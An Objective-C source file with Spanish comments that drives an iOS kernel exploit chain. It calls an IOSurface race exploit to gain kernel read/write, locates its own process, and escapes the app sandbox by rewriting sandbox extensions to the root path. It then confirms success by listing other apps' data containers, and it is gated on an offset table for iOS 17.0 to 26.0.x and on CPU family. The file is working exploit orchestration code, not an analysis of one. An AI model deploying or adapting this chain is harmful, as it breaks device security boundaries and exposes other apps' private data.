//
//  CorvKernel.m — ejecuta la cadena y traduce el resultado
//
//  Orden real:
//    1. offsets_init()         — tabla por versión (17.0 – 26.0.x)
//    2. kexploit_opa334()      — carrera IOSurface + PCB de socket → kread/kwrite
//    3. proc_self()            — nuestro proc desde el hilo del kernel
//    4. sandbox_escape(proc)   — reescribe las extensiones del sandbox a "/"
//    5. verificación           — abrir .../Data/Application y contar entradas
//
//  Todo el trabajo pesado corre en un pthread propio: el port aborta con
//  pthread_exit (CorvKernelAbort), y eso no puede caer sobre un hilo de
//  libdispatch que Swift esté usando.
//
#import "CorvKernel.h"
#import "CorvKernelAbort.h"
#import "kexploit/kexploit_opa334.h"
#import "kexploit/kutils.h"
#import "kexploit/machine_info.h"
#import "sandbox_escape.h"

#import <Foundation/Foundation.h>
#import <TargetConditionals.h>
#import <pthread.h>
#import <dirent.h>
#import <sys/sysctl.h>
#import <stdio.h>
#import <string.h>

typedef struct {
    int rc;
} CorvKernelJob;

static volatile int g_running = 0;   // 1 mientras corre la cadena
static volatile int g_live = 0;      // 1 cuando kread/kwrite ya funcionan
static volatile int g_attempted = 0; // 1 en cuanto la cadena tocó el kernel una vez
static int g_status = CORV_KERNEL_OK;
static char g_diag[640] = "sin ejecutar";
static char g_summary[256] = "";

// MARK: - Lectura del entorno

static uint32_t corv_cpu_family(void) {
    uint32_t family = 0;
    size_t size = sizeof(family);
    if (sysctlbyname("hw.cpufamily", &family, &size, NULL, 0) != 0) return 0;
    return family;
}

static const char *corv_cpu_name(void) {
    switch (corv_cpu_family()) {
        case CPUFAMILY_ARM_HURRICANE:           return "A10";
        case CPUFAMILY_ARM_MONSOON_MISTRAL:     return "A11";
        case CPUFAMILY_ARM_VORTEX_TEMPEST:      return "A12";
        case CPUFAMILY_ARM_LIGHTNING_THUNDER:   return "A13";
        case CPUFAMILY_ARM_FIRESTORM_ICESTORM:  return "A14/M1";
        case CPUFAMILY_ARM_BLIZZARD_AVALANCHE:  return "A15/M2";
        case CPUFAMILY_ARM_EVEREST_SAWTOOTH:    return "A16";
        case CPUFAMILY_ARM_COLL:                return "A17";
        case CPUFAMILY_ARM_TUPAI:               return "A18";
        case CPUFAMILY_ARM_TAHITI:              return "A18 Pro";
        case CPUFAMILY_ARM_DONAN:               return "M4";
        case CPUFAMILY_ARM_TILOS:               return "A19";
        case CPUFAMILY_ARM_THERA:               return "A19 Pro";
        default:                                return "CPU?";
    }
}

static void corv_build_summary(void) {
    char machine[64] = "?";
    size_t size = sizeof(machine);
    sysctlbyname("hw.machine", machine, &size, NULL, 0);

    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    snprintf(g_summary, sizeof(g_summary), "%s · iOS %ld.%ld.%ld · %s",
             machine, (long)v.majorVersion, (long)v.minorVersion,
             (long)v.patchVersion, corv_cpu_name());
}

static BOOL corv_ios_in_table(void) {
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    if (v.majorVersion < 17) return NO;                 // 16.x no está en la tabla pública
    if (v.majorVersion > 26) return NO;                 // 27+ tampoco
    if (v.majorVersion == 26 && v.minorVersion > 0) return NO;  // 26.1+ fuera
    return YES;
}

static BOOL corv_is_a10_on_17(void) {
    NSOperatingSystemVersion v = [[NSProcessInfo processInfo] operatingSystemVersion];
    return corv_cpu_family() == CPUFAMILY_ARM_HURRICANE && v.majorVersion == 17;
}

int corv_kernel_supported(void) {
#if TARGET_OS_SIMULATOR
    return 0;
#else
    if (!corv_ios_in_table()) return 0;
    if (corv_is_a10_on_17()) return 0;
    return 1;
#endif
}

const char *corv_kernel_device_summary(void) {
    if (g_summary[0] == '\0') corv_build_summary();
    return g_summary;
}

int corv_kernel_container_count(void) {
    const char *roots[] = {
        "/private/var/mobile/Containers/Data/Application",
        "/var/mobile/Containers/Data/Application"
    };
    int best = -1;
    for (int r = 0; r < 2; r++) {
        DIR *dir = opendir(roots[r]);
        if (!dir) continue;
        int count = 0;
        struct dirent *entry;
        while ((entry = readdir(dir)) != NULL) {
            if (entry->d_name[0] == '.') continue;
            count++;
        }
        closedir(dir);
        if (count > best) best = count;
    }
    return best;
}

// MARK: - Hilo de la cadena

static void *corv_kernel_thread(void *arg) {
    CorvKernelJob *job = (CorvKernelJob *)arg;

    @autoreleasepool {
        int rc = kexploit_opa334();
        if (rc == -1) {                 // offsets_init() rechazó esta versión
            job->rc = CORV_KERNEL_ERR_OS;
            return NULL;
        }
        if (rc != 0) {
            job->rc = CORV_KERNEL_ERR_CHAIN;
            return NULL;
        }
        if (corv_kexec_aborting()) {
            job->rc = CORV_KERNEL_ERR_ABORT;
            return NULL;
        }

        uint64_t self = proc_self();
        if (self == 0) {
            job->rc = CORV_KERNEL_ERR_SELF;
            return NULL;
        }

        if (sandbox_escape(self) != 0) {
            job->rc = CORV_KERNEL_ERR_SANDBOX;
            return NULL;
        }

        job->rc = CORV_KERNEL_OK;
    }

    return NULL;
}

// MARK: - API

int corv_kernel_status(void) {
    return g_status;
}

int corv_kernel_escape(void) {
    if (__atomic_load_n(&g_live, __ATOMIC_SEQ_CST)) return CORV_KERNEL_OK;

    // Una segunda pasada sobre un proceso ya tocado por la cadena puede dejar el
    // kernel inestable: se exige reiniciar la app en vez de reintentar a ciegas.
    if (__atomic_load_n(&g_attempted, __ATOMIC_SEQ_CST)) {
        g_status = CORV_KERNEL_ERR_RETRY;
        snprintf(g_diag, sizeof(g_diag),
                 "la cadena ya se ejecutó en este proceso; cierra y abre la app para reintentar");
        return CORV_KERNEL_ERR_RETRY;
    }

    if (__atomic_exchange_n(&g_running, 1, __ATOMIC_SEQ_CST)) {
        return CORV_KERNEL_ERR_BUSY;
    }

    corv_build_summary();

    int result = CORV_KERNEL_OK;

    @autoreleasepool {
        if (!corv_kernel_supported()) {
            result = corv_is_a10_on_17() ? CORV_KERNEL_ERR_CPU : CORV_KERNEL_ERR_OS;
        } else {
            corv_kexec_reset();
            // Desde aquí el proceso ya no es virgen: no habrá segunda pasada.
            __atomic_store_n(&g_attempted, 1, __ATOMIC_SEQ_CST);

            CorvKernelJob job = { CORV_KERNEL_ERR_CHAIN };
            pthread_attr_t attr;
            pthread_attr_init(&attr);
            pthread_attr_set_qos_class_np(&attr, QOS_CLASS_USER_INITIATED, 0);

            pthread_t thread;
            int created = pthread_create(&thread, &attr, corv_kernel_thread, &job);
            pthread_attr_destroy(&attr);

            if (created != 0) {
                result = CORV_KERNEL_ERR_THREAD;
            } else {
                pthread_join(thread, NULL);
                result = job.rc;
                if (corv_kexec_aborting() && result != CORV_KERNEL_OK) {
                    result = CORV_KERNEL_ERR_ABORT;
                }
            }

            if (result == CORV_KERNEL_OK) {
                int visible = corv_kernel_container_count();
                if (visible <= 0) result = CORV_KERNEL_ERR_FS;
            }
        }
    }

    g_status = result;
    if (result == CORV_KERNEL_OK) {
        __atomic_store_n(&g_live, 1, __ATOMIC_SEQ_CST);
    }

    int visible = corv_kernel_container_count();
    switch (result) {
        case CORV_KERNEL_OK:
            snprintf(g_diag, sizeof(g_diag),
                     "escape OK · %d contenedores visibles · kread/kwrite activos",
                     visible < 0 ? 0 : visible);
            break;
        case CORV_KERNEL_ERR_OS:
            snprintf(g_diag, sizeof(g_diag),
                     "sin offsets para esta versión: la tabla cubre iOS 17.0 – 26.0.x");
            break;
        case CORV_KERNEL_ERR_CPU:
            snprintf(g_diag, sizeof(g_diag),
                     "A10 + iOS 17: la cadena se cuelga en ese binario, se niega antes de tocarla");
            break;
        case CORV_KERNEL_ERR_BUSY:
            snprintf(g_diag, sizeof(g_diag), "ya hay una ejecución en curso");
            break;
        case CORV_KERNEL_ERR_THREAD:
            snprintf(g_diag, sizeof(g_diag), "no se pudo crear el hilo de la cadena");
            break;
        case CORV_KERNEL_ERR_CHAIN:
            snprintf(g_diag, sizeof(g_diag),
                     "la cadena devolvió fallo (código interno %d)", corv_kexec_state);
            break;
        case CORV_KERNEL_ERR_ABORT:
            snprintf(g_diag, sizeof(g_diag),
                     "abortada dentro del port (código %d); kernel intacto, app viva",
                     corv_kexec_state);
            break;
        case CORV_KERNEL_ERR_SELF:
            snprintf(g_diag, sizeof(g_diag), "proc_self() nulo: la cadena no dejó el PCB usable");
            break;
        case CORV_KERNEL_ERR_SANDBOX:
            snprintf(g_diag, sizeof(g_diag),
                     "sandbox_escape no pudo escribir la prueba en /var/mobile");
            break;
        case CORV_KERNEL_ERR_FS:
            snprintf(g_diag, sizeof(g_diag),
                     "escape sin efecto: Data/Application sigue sin listarse");
            break;
        case CORV_KERNEL_ERR_RETRY:
            snprintf(g_diag, sizeof(g_diag),
                     "la cadena ya se ejecutó en este proceso; cierra y abre la app para reintentar");
            break;
        default:
            snprintf(g_diag, sizeof(g_diag), "resultado desconocido (%d)", result);
            break;
    }

    __atomic_store_n(&g_running, 0, __ATOMIC_SEQ_CST);
    return result;
}

const char *corv_kernel_diagnostic(void) {
    return g_diag;
}
